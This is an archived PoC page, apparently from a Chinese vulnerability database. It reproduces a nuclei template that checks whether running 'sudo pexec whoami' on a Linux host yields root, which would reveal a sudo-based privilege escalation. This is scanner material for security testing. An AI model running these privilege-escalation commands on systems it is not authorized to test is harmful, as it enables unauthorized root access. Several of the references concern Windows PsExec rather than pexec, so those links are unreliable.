---
title: 'privesc-pexec: pexec - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: pexec
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-pexec.yaml
biupoc_url: https://poc.biu.life/ti/65rS_rY0m35SM-y_MIAWRK7wavngWzzdssY8dxwB_g9C31fK81PL0CTVC_BT7i2uTP_ccAfrErS2_pZb5GM
references:
- https://medium.com/tenable-techblog/psexec-local-privilege-escalation-2e8069adc9c8
- https://www.tenable.com/security/research/tra-2020-68
- https://blog.0patch.com/2021/01/local-privilege-escalation-0day-in.html
- https://mygit.osfipin.com/release/139076779
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-pexec.yaml
- https://learn.microsoft.com/en-us/sysinternals/downloads/psexec
---

# privesc-pexec: pexec - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/65rS_rY0m35SM-y_MIAWRK7wavngWzzdssY8dxwB_g9C31fK81PL0CTVC_BT7i2uTP_ccAfrErS2_pZb5GM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：pexec
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The term "pexec" typically refers to the "privileged execution" of a command or program.

## PoC

```yaml
id: privesc-pexec

info:
  name: pexec - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    The term "pexec" typically refers to the "privileged execution" of a command or program.
  reference:
    - https://gtfobins.github.io/gtfobins/pexec/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,pexec,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      pexec whoami

  - engine:
      - sh
      - bash
    source: |
      sudo pexec whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022100de37bdf596ffb4626b12296c771186fec148695b0eddf24491a7861479a76d6a022033304a3c5d01e3f2037c9f35445b551dd13f1344c828348c59972410e6b5b1f4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-pexec-pexec-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-pexec-pexec-privilege-escalation.yaml)


## 参考链接

- https://medium.com/tenable-techblog/psexec-local-privilege-escalation-2e8069adc9c8
- https://www.tenable.com/security/research/tra-2020-68
- https://blog.0patch.com/2021/01/local-privilege-escalation-0day-in.html
- https://mygit.osfipin.com/release/139076779
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-pexec.yaml
- https://learn.microsoft.com/en-us/sysinternals/downloads/psexec
